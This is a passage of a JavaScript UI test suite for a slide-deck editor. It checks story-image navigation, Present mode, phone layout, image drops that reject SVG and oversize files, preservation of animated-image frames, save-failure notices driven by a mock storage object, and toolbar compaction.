      _wp5bWheel(60);
      await _wp5bHold(() => _wp5Grid() && _wp5Key() === here, "two 60 px wheels 400 ms apart moved the story");
      // Two halves inside the 200 ms window add up to one step.
      _wp5bWheel(60); await _wait(30); _wp5bWheel(60);
      await _waitFor(() => _wp5ZoomedAt(1), 2000).catch(() => { throw new Error(`60+60 px did not step to image 1 (${_wp5bState()})`); });
      // One large delta is one step, not three.
      await _wait(260); _wp5bWheel(360);
      await _waitFor(() => _wp5ZoomedAt(2), 2000).catch(() => { throw new Error(`a 360 px wheel did not step to image 2 (${_wp5bState()})`); });
      await _wp5bHold(() => _wp5ZoomedAt(2), "a 360 px wheel did more than one step");
    });
  }},
  { name: "touch swipe left steps forward, swipe right steps back; short or vertical swipes do nothing", fn: async () => {
    await _wp5OnSlide("WP5b swipe", 4, { story: true }, async () => {
      const here = _wp5Key();
      await _wp5Enter();
      await _wp5bSwipeStep(-200, () => _wp5ZoomedAt(1), "image 1");
      await _wp5bSwipeStep(-200, () => _wp5ZoomedAt(2), "image 2");
      await _wp5bSwipeStep(200, () => _wp5ZoomedAt(1), "image 1 (back)");
      // Under the 50 px threshold: no step.
      await _wp5bSwipe(-30);
      await _wp5bHold(() => _wp5ZoomedAt(1), "a 30 px swipe moved the story");
      // Mostly vertical: no step.
      await _wp5bSwipe(-60, 220);
      await _wp5bHold(() => _wp5ZoomedAt(1), "a vertical swipe moved the story");
      await _wp5bSwipeStep(200, _wp5Grid, "grid before image 1");
      if (_wp5Key() !== here) throw new Error("left the slide at the first grid");
      await _wp5bSwipeStep(200, () => _wp5Key() !== here, "previous slide");
    });
  }},
  { name: "▶ Preview opens Present on this slide at the grid; Esc returns to the editor on the same slide", fn: async () => {
    await _wp5OnSlide("WP5b preview", 3, { story: true }, async () => {
      const here = _wp5Key();
      const btn = await _waitFor(() => _$("[data-testid='story-preview']"), 2000).catch(() => { throw new Error("no ▶ Preview button on a story slide"); });
      _click(btn);
      await _waitFor(() => _wp5Fs() && !_$("header"), 2500).catch(() => { throw new Error("▶ Preview did not open Present"); });
      await _mrdFrame();
      if (_wp5Key() !== here) throw new Error(`Present opened on ${_wp5Key()}, expected ${here}`);
      if (_wp5Layer()) throw new Error("Preview opened zoomed, expected the grid (step 0)");
      await _wp5Step("ArrowRight", () => _wp5ZoomedAt(1), "image 1");
      await _wp5Step("Escape", _wp5Grid, "grid after Esc");
      if (!_wp5Fs()) throw new Error("Esc while zoomed left Present");
      document.activeElement?.blur?.(); _key("Escape");
      await _waitFor(() => !_wp5Fs() && _$("header"), 2500).catch(() => { throw new Error("Esc on the grid did not return to the editor"); });
      if (_wp5Key() !== here) throw new Error(`editor is on ${_wp5Key()} after Esc, expected ${here}`);
      await _waitFor(() => _$("[data-testid='story-preview']"), 2000).catch(() => { throw new Error("the editor toolbar did not come back"); });
    });
  }},
  { name: "phone size: toolbar shows story icons only; zoomed image takes the full width, index row sits under it", fn: async () => {
    await _wp5OnSlide("WP5b phone", 4, { story: true }, async () => {
      const here = _wp5Key();
      await _wp5bPhone(async (root) => {
        const tog = await _waitFor(() => _$("[data-testid='story-toggle']"), 2500).catch(() => { throw new Error("no story toggle in the phone layout"); });
        const pre = _$("[data-testid='story-preview']");
        if (!pre) throw new Error("no ▶ Preview button in the phone layout");
        for (const [b, icon] of [[tog, "🎞"], [pre, "▶"]]) {
          const txt = (b.textContent || "").trim();
          if (txt !== icon || b.querySelector("span")) throw new Error(`phone toolbar button shows ${JSON.stringify(txt)}, expected the icon ${icon} only`);
        }
        if (_wp5Key() !== here) throw new Error("the phone layout changed the slide");
        _click(pre);
        await _waitFor(() => _wp5Fs(), 2500).catch(() => { throw new Error("▶ Preview did not open Present in the phone layout"); });
        await _mrdFrame();
        const R = root.getBoundingClientRect();
        if (R.width > 391) throw new Error(`phone box is ${Math.round(R.width)} px wide`);
        for (let k = 1; k <= 4; k++) {
          await _wp5Step("ArrowRight", () => _wp5ZoomedAt(k), `image ${k}`);
          await _wait(420); await _mrdFrame(); // let the 350 ms zoom finish
          const rail = _$("[data-story-rail]", _wp5Layer()).getBoundingClientRect();
          const box = _$("[data-story-image]", _wp5Layer()).getBoundingClientRect();
          const img = _wp5bLayerImg()?.getBoundingClientRect();
          if (!(rail.width > 0 && rail.height > 0)) throw new Error(`image ${k}: the rail has no size (${_wp5bBox(rail)})`);
          if (!(box.width > 20 && box.height > 20)) throw new Error(`image ${k}: the zoomed image box is too small (${_wp5bBox(box)})`);
          if (!_wp5bInside(rail, R)) throw new Error(`image ${k}: rail ${_wp5bBox(rail)} is outside the phone box ${_wp5bBox(R)}`);
          if (!_wp5bInside(box, R)) throw new Error(`image ${k}: image box ${_wp5bBox(box)} is outside the phone box ${_wp5bBox(R)}`);
          if (img && !_wp5bInside(img, box)) throw new Error(`image ${k}: the zoomed img ${_wp5bBox(img)} spills out of its box ${_wp5bBox(box)}`);
          if (_wp5bOverlap(rail, box) > 1) throw new Error(`image ${k}: rail ${_wp5bBox(rail)} overlaps the image box ${_wp5bBox(box)}`);
          const thumbs = _$$("[data-story-rail] > *", _wp5Layer()).map((t) => t.getBoundingClientRect());
          if (thumbs.length !== 4) throw new Error(`image ${k}: rail has ${thumbs.length} thumbs, expected 4`);
          thumbs.forEach((t, i) => {
            if (!(t.width > 0 && t.height > 0)) throw new Error(`image ${k}: thumb ${i + 1} has no size`);
            if (!_wp5bInside(t, rail)) throw new Error(`image ${k}: thumb ${i + 1} ${_wp5bBox(t)} is outside the rail ${_wp5bBox(rail)}`);
            if (_wp5bOverlap(t, box) > 1) throw new Error(`image ${k}: thumb ${i + 1} overlaps the image box`);
            if (i > 0 && t.left < thumbs[i - 1].right - 1) throw new Error(`image ${k}: thumbs ${i} and ${i + 1} overlap`);
          });
          // Portrait canvas: the index is a row under the image (no side rail),
          // so the image box keeps almost the full phone width.
          if (rail.top < box.bottom - 1) throw new Error(`image ${k}: index row ${_wp5bBox(rail)} is not under the image box ${_wp5bBox(box)}`);
          if (box.width < R.width - 24) throw new Error(`image ${k}: image box is ${Math.round(box.width)} px wide in a ${Math.round(R.width)} px phone`);
        }
        await _wp5Exit();
      });
    });
  }},
  { name: "10 large images (1600x900): every Present step shows the right image in time, no console errors", fn: async () => {
    const big = Array.from({ length: 10 }, (_, k) => _wp5bBig(k));
    const errs = [];
    const ce = console.error;
    const onErr = (e) => errs.push(String(e?.message || e?.reason || e).slice(0, 160));
    console.error = (...a) => { errs.push(a.map((x) => String(x)).join(" ").slice(0, 160)); ce.apply(console, a); };
    window.addEventListener("error", onErr); window.addEventListener("unhandledrejection", onErr);
    try {
      await _wp5OnSlide("WP5b big", 2, { story: true }, async () => {
        const mark = "WP5b ten big";
        await _mrdInject([{ type: "heading", text: mark }, ...big.map((src) => ({ type: "image", src }))], { imageCols: undefined, story: true },
          (vp) => vp?.textContent.includes(mark) && vp.querySelectorAll("img").length >= 10 ? vp : null);
        const srcs = _wp5ImgSrcs();
        if (srcs.length !== 10 || new Set(srcs).size !== 10) throw new Error(`deck has ${srcs.length} images (${new Set(srcs).size} distinct), expected 10`);
        if (srcs.some((s, i) => s !== big[i])) throw new Error("the deck changed an image src on load");
        const here = _wp5Key();
        await _wp5Enter();
        const times = [];
        for (let k = 1; k <= 10; k++) {
          document.activeElement?.blur?.();
          const t0 = performance.now();
          _key("ArrowRight");
          await _waitFor(() => { const im = _wp5bLayerImg(); return _wp5ZoomedAt(k) && im && im.getAttribute("src") === srcs[k - 1] && im.complete && im.naturalWidth === 1600 && im.naturalHeight === 900; }, 3000)
            .catch(() => { const im = _wp5bLayerImg(); throw new Error(`image ${k}: not shown (${_wp5bState()}, src ok=${im?.getAttribute("src") === srcs[k - 1]}, size=${im?.naturalWidth}x${im?.naturalHeight})`); });
          times.push(Math.round(performance.now() - t0));
          if (times[k - 1] > 1500) throw new Error(`image ${k} took ${times[k - 1]} ms (limit 1500); times ${times.join(",")}`);
          if (_wp5Key() !== here) throw new Error(`left the slide at image ${k}`);
        }
        await _wp5Step("ArrowRight", _wp5Grid, "grid after image 10");
      });
    } finally {
      console.error = ce;
      window.removeEventListener("error", onErr); window.removeEventListener("unhandledrejection", onErr);
    }
    if (errs.length) throw new Error(`console errors: ${errs.slice(0, 3).join(" | ")}`);
  }},
]);

uiSuite("wp5-image-drop", [
  { name: "OS drop keeps file order; stored src is a safe JPEG data URI; no blob:", fn: async () => {
    await _wp5OnSlide("WP5 drop", 0, {}, async (vp) => {
      const title = _wp5Deck().deckTitle;
      const files = [await _rfiPng(200, 100, 0), await _rfiPng(300, 100, 1), await _rfiPng(400, 100, 2)];
      const ev = _wp5Drop(vp, files);
      if (!ev.defaultPrevented) throw new Error("image drop was not taken by the slide panel");
      await _waitFor(() => _wp5ImgSrcs().length === 3, 10000).catch(() => { throw new Error(`slide has ${_wp5ImgSrcs().length} images after the drop`); });
      const src = _wp5ImgSrcs();
      src.forEach((s, i) => { if (!SAFE_RASTER_DATA_IMAGE.test(s) || !/^data:image\/jpeg;base64,/i.test(s)) throw new Error(`image ${i + 1} src is not a safe JPEG data URI`); });
      const asp = await Promise.all(src.map(_wp5Aspect));
      if (![2, 3, 4].every((a, i) => Math.abs(asp[i] - a) < 0.1)) throw new Error(`drop order lost: aspects ${asp.map((a) => a.toFixed(2)).join(",")}`);
      _wp5NoBlob();
      if (_wp5Deck().deckTitle !== title) throw new Error("image drop changed the deck");
    });
  }},
  { name: "mixed image drop: SVG and oversize files are rejected, images kept, deck kept", fn: async () => {
    await _wp5OnSlide("WP5 drop mixed", 0, {}, async (vp) => {
      const title = _wp5Deck().deckTitle;
      const svg = new File(['<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10"/></svg>'], "a.svg", { type: "image/svg+xml" });
      const big = new File([new Uint8Array(26 * 1024 * 1024)], "big.png", { type: "image/png" });
      const files = [await _rfiPng(200, 100, 0), svg, big, await _rfiPng(300, 100, 1)];
      const ev = _wp5Drop(vp, files);
      if (!ev.defaultPrevented) throw new Error("mixed drop was not taken by the slide panel");
      const msg = await _waitFor(() => _wp5Toast(/not added/), 10000).catch(() => { throw new Error("no reject notice"); });
      if (msg !== "Added 2 · 2 not added") throw new Error(`notice is ${JSON.stringify(msg)}`);
      const src = _wp5ImgSrcs();
      if (src.length !== 2) throw new Error(`slide has ${src.length} images, expected 2`);
      if (!src.every((s) => /^data:image\/jpeg;base64,/i.test(s) && SAFE_RASTER_DATA_IMAGE.test(s))) throw new Error("a kept src is not a safe JPEG data URI");
      const asp = await Promise.all(src.map(_wp5Aspect));
      if (Math.abs(asp[0] - 2) > 0.1 || Math.abs(asp[1] - 3) > 0.1) throw new Error("mixed drop lost the image order");
      _wp5NoBlob();
      await _wait(300);
      if (_wp5Deck().deckTitle !== title) throw new Error("a mixed image drop changed the deck");
    });
  }},
  { name: "a drop of a .vela file plus an image loads the deck and adds no image", fn: async () => {
    await _wp5Exit(); await _selectFirstModule();
    const title = _wp5Deck().deckTitle;
    const deck = { deckTitle: "WP5 mixed deck", lanes: [{ id: "wp5x", title: "WP5 lane", items: [{ id: "wp5xm", title: "WP5 mixed module", slides: [{ blocks: [{ type: "heading", text: "WP5 MIXED DECK" }] }] }] }] };
    const vela = new File([JSON.stringify(deck)], "mixed.vela", { type: "" });
    try {
      _wp5Drop(_mrdViewport(), [await _rfiPng(200, 100, 0), vela]);
      await _waitFor(() => _wp5Deck().deckTitle === "WP5 mixed deck", 5000).catch(() => { throw new Error(`deck not loaded, title is ${JSON.stringify(_wp5Deck().deckTitle)}`); });
      await _waitReal(300);
      if (_wp5Deck().firstBlockText !== "WP5 MIXED DECK") throw new Error("loaded deck content is wrong");
      const n = _wp5ImgSrcs().length;
      if (n !== 0) throw new Error(`mixed drop added ${n} image(s) to the loaded deck`);
      _wp5NoBlob();
    } finally {
      if (!_hooks().restoreStartupDeck?.()) throw new Error("could not restore the demo deck");
      await _waitFor(() => _wp5Deck().deckTitle === title, 3000).catch(() => { throw new Error("demo deck not restored"); });
      await _selectFirstModule();
    }
  }},
  { name: "FX2a: images-only drop in Present shows a toast; deck unchanged", fn: async () => {
    await _wp5OnSlide("WP5 drop present", 2, {}, async () => {
      await _wp5Enter();
      const title = _wp5Deck().deckTitle, before = JSON.stringify(_wp5Cur());
      const target = document.elementFromPoint(innerWidth / 2, innerHeight / 2) || document.body;
      const files = [await _rfiPng(200, 100, 0), await _rfiPng(300, 100, 1)];
      _wp5Drop(target, files, ["dragenter", "dragover"]);
      await _waitFor(() => _$text("Exit Present to add images"), 2000).catch(() => { throw new Error("drag overlay does not say to exit Present"); });
      _wp5Drop(target, files, ["drop"]);
      await _waitFor(() => _wp5Toast(/^Exit Present to add images$/), 2000).catch(() => { throw new Error("no 'Exit Present to add images' toast"); });
      await _wait(800);
      const leaf = _$$("*").filter((el) => el.children.length === 0 && (el.textContent || "").includes("Exit Present to add images"));
      if (leaf.some((el) => !el.closest(".nav-toast-in, .nav-toast-out"))) throw new Error("drag overlay still shown after the drop");
      if (!_wp5Fs()) throw new Error("drop left Present");
      if (_wp5Deck().deckTitle !== title || JSON.stringify(_wp5Cur()) !== before) throw new Error("drop in Present changed the deck");
    });
  }},
  { name: "a .vela-only drop still loads a deck", fn: async () => {
    await _wp5Exit(); await _selectFirstModule();
    const title = _wp5Deck().deckTitle;
    const deck = { deckTitle: "WP5 dropped deck", lanes: [{ id: "wp5l", title: "WP5 lane", items: [{ id: "wp5m", title: "WP5 dropped module", slides: [{ blocks: [{ type: "heading", text: "WP5 DROPPED DECK" }] }] }] }] };
    const vela = new File([JSON.stringify(deck)], "wp5.vela", { type: "" });
    try {
      _wp5Drop(_mrdViewport(), [vela]);
      await _waitFor(() => _wp5Deck().deckTitle === "WP5 dropped deck", 5000).catch(() => { throw new Error(`deck not loaded, title is ${JSON.stringify(_wp5Deck().deckTitle)}`); });
      _wp5NoBlob();
    } finally {
      if (!_hooks().restoreStartupDeck?.()) throw new Error("could not restore the demo deck");
      await _waitFor(() => _wp5Deck().deckTitle === title, 3000).catch(() => { throw new Error("demo deck not restored"); });
      await _selectFirstModule();
    }
  }},
]);

// ── Animated images: paste and drop keep every frame ─────────────────────
// 48×48 two-frame GIF (red, blue) and a one-frame GIF. A canvas re-encode keeps
// only the first frame, so the stored src must be the original GIF bytes.
const _animGifUri = "data:image/gif;base64,R0lGODlhMAAwAIEAANweHgAAAAAAAAAAACH/C05FVFNDQVBFMi4wAwEAAAAh+QQAKAAAACwAAAAAMAAwAAAITwABCBxIsKDBgwgTKlzIsKHDhxAjSpxIsaLFixgzatzIsaPHjyBDihxJsqTJkyhTqlzJsqXLlzBjypxJs6bNmzhz6tzJs6fPn0CDCh2qMSAAIfkEASgAAQAsAAAAADAAMACBHjzcAAAAAAAAAAAACE8AAQgcSLCgwYMIEypcyLChw4cQI0qcSLGixYsYM2rcyLGjx48gQ4ocSbKkyZMoU6pcybKly5cwY8qcSbOmzZs4c+rcybOnz59AgwodqjEgADs=";
const _stillGifUri = "data:image/gif;base64,R0lGODdhMAAwAIEAANweHgAAAAAAAAAAACwAAAAAMAAwAEAITwABCBxIsKDBgwgTKlzIsKHDhxAjSpxIsaLFixgzatzIsaPHjyBDihxJsqTJkyhTqlzJsqXLlzBjypxJs6bNmzhz6tzJs6fPn0CDCh2qMSAAOw==";
const _animWebpUri = "data:image/webp;base64,UklGRogAAABXRUJQVlA4WAoAAAACAAAALwAALwAAQU5JTQYAAAAAAAAAAABBTk1GKgAAAAAAAAAAAC8AAC8AAJABAAJWUDhMEQAAAC8vwAsAB1CPctej/4GI6H8AAEFOTUYqAAAAAAAAAAAALwAALwAAkAEAAFZQOEwRAAAALy/ACwAHUJ56lLv/gYjofwAA";
const _animPngUri = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAADAAAAAwCAIAAADYYG7QAAAACGFjVEwAAAACAAAAAPONk3AAAAAaZmNUTAAAAAAAAAAwAAAAMAAAAAAAAAAAAAIABQAAgfu6QgAAAEpJREFUeJztziEBACEAADEgCP1DEQb/5iQvtgSbZ+/xJ+t14EuoCBWhIlSEilARKkJFqAgVoSJUhIpQESpCRagIFaEiVISKUBEqF/E8AXjRfPW9AAAAGmZjVEwAAAABAAAAMAAAADAAAAAAAAAAAAACAAUAABqIUJYAAABQZmRBVAAAAAJ4nO3OMQHAIADAMEDIlOBfBWL27+nJjkRB5rPP+JN1O/AlVISKUBEqQkWoCBWhIlSEilARKkJFqAgVoSJUhIpQESpCRagIlRcfYAGWtJmGoQAAAABJRU5ErkJggg==";
// Bytes of a data URI, optionally with a changed type label or patched bytes.
const _animBytes = (uri) => { const bin = atob(uri.split(",")[1]); const u8 = new Uint8Array(bin.length); for (let i = 0; i < bin.length; i++) u8[i] = bin.charCodeAt(i); return u8; };
const _animPaste1 = async (u8, name, type) => { _h1Paste([new File([u8], name, { type })]); await _waitFor(() => _wp5ImgSrcs().length === 1, 10000).catch(() => { throw new Error(`${name} was not pasted`); }); return _wp5ImgSrcs()[0]; };
const _animFile = async (uri, name) => { const bin = atob(uri.split(",")[1]); const u8 = new Uint8Array(bin.length); for (let i = 0; i < bin.length; i++) u8[i] = bin.charCodeAt(i); return new File([u8], name, { type: "image/gif" }); };
// R1 helpers: a stand-in host store for MASTER_KEY whose good and refused
// writes finish after set delays (out-of-order results), on a slide that holds
// one 2,000,000-char image. ctl: limit (chars), lastOk, pending (writes open).
const _r1Dup = () => { const b = _$("[data-testid='slide-toolbar'] button[title='Duplicate slide']"); if (!b) throw new Error("no Duplicate button"); b.click(); };
const _r1Store = async ({ okDelay, failDelay }, body) => {
  const hadStorage = !!window.storage;
  if (!hadStorage) { const mem = new Map(); window.storage = { get: async (k) => (mem.has(k) ? { value: mem.get(k) } : null), set: async (k, v) => { mem.set(k, v); }, delete: async (k) => { mem.delete(k); } }; }
  const st = window.storage, orig = st.set;
  const ctl = { limit: Infinity, lastOk: 0, pending: 0 };
  st.set = (k, v) => {
    if (k !== MASTER_KEY) return orig.call(st, k, v);
    const len = String(v).length, ok = len <= ctl.limit;
    ctl.pending++;
    return new Promise((res, rej) => setTimeout(() => { ctl.pending--; if (ok) { ctl.lastOk = len; orig.call(st, k, v).then(res, rej); } else rej(new Error("over cap (test)")); }, ok ? okDelay : failDelay));
  };
  try {
    await _wp5OnSlide("R1 order", 0, {}, async () => {
      await _mrdInject([{ type: "heading", text: "R1 order" }, { type: "image", src: "data:image/jpeg;base64," + "A".repeat(2000000) }], { imageCols: undefined },
        (vp) => vp?.textContent.includes("R1 order") && vp.querySelector("img") ? vp : null);
      await _waitFor(() => ctl.lastOk >= 2000000 && ctl.pending === 0, 15000).catch(() => { throw new Error("the deck with the image was not saved"); });
      await body(ctl);
    });
  } finally {
    st.set = orig;
    if (!hadStorage) delete window.storage;
    _$("[data-testid='storage-save-failed-dismiss']")?.click();
  }
};
uiSuite("animated-image-keep", [
  { name: "paste an animated GIF: stored src is the original GIF, rendered img uses it", fn: async () => {
    await _wp5OnSlide("ANIM paste", 0, {}, async () => {
      _h1Paste([await _animFile(_animGifUri, "a.gif")]);
      await _waitFor(() => _wp5ImgSrcs().length === 1, 10000).catch(() => { throw new Error("animated GIF was not pasted"); });
      const src = _wp5ImgSrcs()[0];
      if (src !== _animGifUri) throw new Error(`stored src is not the original GIF (${String(src).slice(0, 30)})`);
      await _waitFor(() => _$$("img", _mrdViewport()).some((im) => im.getAttribute("src") === _animGifUri), 3000).catch(() => { throw new Error("slide img does not show the GIF"); });
      _wp5NoBlob();
    });
  }},
  { name: "drop an animated GIF: stored src is the original GIF", fn: async () => {
    await _wp5OnSlide("ANIM drop", 0, {}, async (vp) => {
      const ev = _wp5Drop(vp, [await _animFile(_animGifUri, "a.gif")]);
      if (!ev.defaultPrevented) throw new Error("GIF drop was not taken by the slide panel");
      await _waitFor(() => _wp5ImgSrcs().length === 1, 10000).catch(() => { throw new Error("animated GIF was not dropped"); });
      if (_wp5ImgSrcs()[0] !== _animGifUri) throw new Error("dropped GIF lost its frames (src was re-encoded)");
    });
  }},
  { name: "paste an animated WebP and an APNG (also labelled image/apng): original frames kept", fn: async () => {
    await _wp5OnSlide("ANIM webp", 0, {}, async () => {
      const src = await _animPaste1(_animBytes(_animWebpUri), "a.webp", "image/webp");
      if (src !== _animWebpUri) throw new Error(`WebP was re-encoded (${String(src).slice(0, 30)})`);
    });
    await _wp5OnSlide("ANIM apng", 0, {}, async () => {
      const src = await _animPaste1(_animBytes(_animPngUri), "a.png", "image/png");
      if (src !== _animPngUri) throw new Error(`APNG was re-encoded (${String(src).slice(0, 30)})`);
    });
    await _wp5OnSlide("ANIM apng label", 0, {}, async () => {
      const src = await _animPaste1(_animBytes(_animPngUri), "a.apng", "image/apng");
      if (src !== _animPngUri) throw new Error(`image/apng was not kept as image/png (${String(src).slice(0, 30)})`);
    });
  }},
  { name: "GIF bytes labelled image/png are not kept raw (type must match the bytes)", fn: async () => {
    await _wp5OnSlide("ANIM mismatch", 0, {}, async () => {
      const src = await _animPaste1(_animBytes(_animGifUri), "fake.png", "image/png");
      if (src.split(",")[1] === _animGifUri.split(",")[1]) throw new Error("mislabelled GIF bytes were stored raw");
      if (!SAFE_RASTER_DATA_IMAGE.test(src)) throw new Error("stored src is not a safe raster data URI");
    });
  }},
  { name: "animated GIF over the frame-size cap: added as still, notice says so", fn: async () => {
    await _wp5OnSlide("ANIM big canvas", 0, {}, async () => {
      // Same frames, logical screen 2100×2100 (4.41 Mpx > ANIMATED_MAX_FRAME_PIXELS).
      const u8 = _animBytes(_animGifUri); u8[6] = 2100 & 255; u8[7] = 2100 >> 8; u8[8] = 2100 & 255; u8[9] = 2100 >> 8;
      const src = await _animPaste1(u8, "big.gif", "image/gif");
      if (/^data:image\/gif/i.test(src)) throw new Error("over-cap GIF was kept raw");
      const msg = await _waitFor(() => _wp5Toast(/too large to animate/), 5000).catch(() => { throw new Error("no 'too large to animate' notice"); });
      if (msg !== "1 animated image too large to animate, added as still") throw new Error(`notice is ${JSON.stringify(msg)}`);
    });
  }},
  { name: "deck over the animation budget: pasted GIF is stored still, notice says so", fn: async () => {
    await _wp5OnSlide("ANIM budget", 0, {}, async () => {
      // One filler image as large as the whole budget: any kept animation is over it.
      const filler = "data:image/jpeg;base64," + "A".repeat(animatedDeckBudget());
      await _mrdInject([{ type: "heading", text: "ANIM budget" }, { type: "image", src: filler }], { imageCols: undefined },
        (vp) => vp?.textContent.includes("ANIM budget") && vp.querySelector("img") ? vp : null);
      _h1Paste([await _animFile(_animGifUri, "a.gif")]);
      await _waitFor(() => _wp5ImgSrcs().length === 2, 10000).catch(() => { throw new Error("GIF was not pasted"); });
      const src = _wp5ImgSrcs()[1];
      if (/^data:image\/gif/i.test(src)) throw new Error("GIF kept although the deck is over the animation budget");
      if (!SAFE_RASTER_DATA_IMAGE.test(src)) throw new Error("stored src is not a safe raster data URI");
      const msg = await _waitFor(() => _wp5Toast(/deck image limit/), 5000).catch(() => { throw new Error("no deck-limit notice"); });
      if (msg !== "1 animated image added as still: deck image limit reached") throw new Error(`notice is ${JSON.stringify(msg)}`);
    });
  }},
  { name: "V5: an over-cap animation whose slide is deleted before it lands: no 'added as still' notice", fn: async () => {
    await _wp5OnSlide("ANIM gone", 0, {}, async () => {
      const u8 = _animBytes(_animGifUri); u8[6] = 2100 & 255; u8[7] = 2100 >> 8; u8[8] = 2100 & 255; u8[9] = 2100 >> 8;
      _h1Paste([new File([u8], "big.gif", { type: "image/gif" })]);
      // Same task as the paste: delete the target slide before the image decodes.
      const del = _$("[data-testid='slide-toolbar'] button[title^='Delete slide']");
      if (!del) throw new Error("no Delete slide button");
      del.click();
      await _wait(1500);
      const msg = _wp5Toast(/too large to animate/);
      if (msg) throw new Error(`notice for an image that was not added: ${JSON.stringify(msg)}`);
    });
  }},
  { name: "V2: a save the host refuses (Duplicate past its cap) shows Save failed until a save succeeds", fn: async () => {
    if (VELA_LOCAL_MODE) throw new Error("battery runs in local mode; storage saves are off");
    // The offline harness has no host storage: stand in an in-memory one.
    const hadStorage = !!window.storage;
    if (!hadStorage) { const mem = new Map(); window.storage = { get: async (k) => (mem.has(k) ? { value: mem.get(k) } : null), set: async (k, v) => { mem.set(k, v); }, delete: async (k) => { mem.delete(k); } }; }
    const st = window.storage, orig = st.set;
    let limit = Infinity, lastLen = 0, lastOk = 0;
    // A host cap stand-in: refuse any value over `limit` chars, as a real cap would.
    st.set = (k, v) => { if (k !== MASTER_KEY) return orig.call(st, k, v); lastLen = String(v).length; if (lastLen > limit) return Promise.reject(new Error("over cap (test)")); lastOk = lastLen; return orig.call(st, k, v); };
    try {
      await _wp5OnSlide("V2 cap", 0, {}, async () => {
        const big = "data:image/jpeg;base64," + "A".repeat(2000000);
        await _mrdInject([{ type: "heading", text: "V2 cap" }, { type: "image", src: big }], { imageCols: undefined },
          (vp) => vp?.textContent.includes("V2 cap") && vp.querySelector("img") ? vp : null);
        await _waitFor(() => lastOk >= 2000000, 10000).catch(() => { throw new Error("the deck with the image was not saved"); });
        if (_$("[data-testid='storage-save-failed']")) throw new Error("Save failed shown for a good save");
        limit = lastOk + 1000000;
        const dup = _$("[data-testid='slide-toolbar'] button[title='Duplicate slide']");
        if (!dup) throw new Error("no Duplicate button");
        dup.click();
        await _waitFor(() => _$("[data-testid='storage-save-failed']"), 10000).catch(() => { throw new Error(`no Save failed notice (last save ${lastLen} chars, cap ${limit})`); });
        await _wait(2500);
        if (!_$("[data-testid='storage-save-failed']")) throw new Error("Save failed notice went away before a save succeeded");
        const dis = _$("[data-testid='storage-save-failed-dismiss']");
        if (!dis || dis.tagName !== "BUTTON" || !dis.getAttribute("aria-label")) throw new Error("the notice's dismiss control is not a labelled button (keyboard)");
        document.activeElement?.blur?.(); _key("z", { ctrlKey: true });
        await _waitFor(() => !_$("[data-testid='storage-save-failed']"), 10000).catch(() => { throw new Error("Save failed notice stays after a good save"); });
      });
    } finally {
      st.set = orig;
      if (!hadStorage) delete window.storage;
    }
  }},
  { name: "R1: a slow good save that lands after a newer refused save does not clear Save failed", fn: async () => {
    await _r1Store({ okDelay: 4000, failDelay: 0 }, async (ctl) => {
      ctl.limit = ctl.lastOk + 3000000; // one duplicate fits, two do not
      _r1Dup();
      await _waitFor(() => ctl.pending > 0, 10000).catch(() => { throw new Error("the first duplicate was not saved"); });
      _r1Dup();
      await _waitFor(() => _$("[data-testid='storage-save-failed']"), 10000).catch(() => { throw new Error("no Save failed notice for the refused save"); });
      await _waitFor(() => ctl.pending === 0, 15000).catch(() => { throw new Error("the slow save did not finish"); });
      await _wait(300);
      if (!_$("[data-testid='storage-save-failed']")) throw new Error("an older good save cleared the notice for a newer refused save");
    });
  }},
  { name: "R1: a slow refused save that lands after a newer good save shows no stale Save failed", fn: async () => {
    await _r1Store({ okDelay: 0, failDelay: 4000 }, async (ctl) => {
      ctl.limit = ctl.lastOk + 1000000; // a duplicate does not fit
      _r1Dup();
      await _waitFor(() => ctl.pending > 0, 10000).catch(() => { throw new Error("the duplicate save did not start"); });
      document.activeElement?.blur?.(); _key("z", { ctrlKey: true });
      await _waitFor(() => ctl.pending === 0, 15000).catch(() => { throw new Error("the slow refusal did not finish"); });
      await _wait(300);
      if (_$("[data-testid='storage-save-failed']")) throw new Error("an older refused save showed Save failed after a newer good save");
    });
  }},
  { name: "paste a still GIF: re-encoded as before (not stored raw)", fn: async () => {
    await _wp5OnSlide("ANIM still", 0, {}, async () => {
      _h1Paste([await _animFile(_stillGifUri, "s.gif")]);
      await _waitFor(() => _wp5ImgSrcs().length === 1, 10000).catch(() => { throw new Error("still GIF was not pasted"); });
      const src = _wp5ImgSrcs()[0];
      if (/^data:image\/gif/i.test(src)) throw new Error("still GIF was stored raw");
      if (!SAFE_RASTER_DATA_IMAGE.test(src)) throw new Error("stored src is not a safe raster data URI");
    });
  }},
]);

// ── Slide toolbar auto-compact ───────────────────────────────────────────
// Slide toolbar auto-compact: one row at any width; labels hide from the right.
const _tbEl = () => _$("[data-testid='slide-toolbar']");
const _tbButtons = () => Array.from(_tbEl()?.querySelectorAll("button") || []);
const _tbOneRow = () => { const el = _tbEl(), c = _tbButtons().map((b) => { const r = b.getBoundingClientRect(); return r.top + r.height / 2; }); return c.length > 0 && c.every((y) => Math.abs(y - c[0]) < 2) && el.scrollWidth <= el.clientWidth + 1; }; // one row, and the row fits
const _tbAtWidth = async (w, body) => {
  await _selectFirstModule();
  const el = await _waitFor(_tbEl, 3000).catch(() => { throw new Error("no slide toolbar"); });
  const old = el.style.width;
  try { el.style.width = w + "px"; await _wait(250); await body(el); }
  finally { el.style.width = old; await _wait(150); }
};
uiSuite("toolbar-auto-compact", [
  { name: "narrow toolbar: all buttons share one row", fn: async () => {
    await _tbAtWidth(620, async () => {
      if (!_tbOneRow()) throw new Error(`toolbar buttons wrap to more than one row (${_tbButtons().map((b) => Math.round(b.getBoundingClientRect().top)).join(",")})`);
    });
  }},
  { name: "narrow toolbar: a button with a hidden label has an aria-label", fn: async () => {
    await _tbAtWidth(620, async () => {
      const ov = _$("[data-testid='editor-gallery-toggle']");
      if (!ov) throw new Error("no Overview button");
      if (ov.querySelector("span")) throw new Error("the rightmost label (Overview) is still shown at 620 px");
      if (ov.getAttribute("aria-label") !== "Overview") throw new Error(`Overview aria-label is ${ov.getAttribute("aria-label")}`);
      if (!ov.title) throw new Error("Overview lost its title tooltip");
      const firstLabelled = _tbButtons()[0];
      if (!firstLabelled.querySelector("span")) throw new Error("the leftmost label hid before the rightmost labels");
    });
  }},
  { name: "wide toolbar: all labels show, no aria-label added", fn: async () => {
    await _tbAtWidth(2400, async () => {
      const bad = _tbButtons().filter((b) => !b.querySelector("span"));
      if (bad.length) throw new Error(`${bad.length} button(s) without a label at 2400 px`);
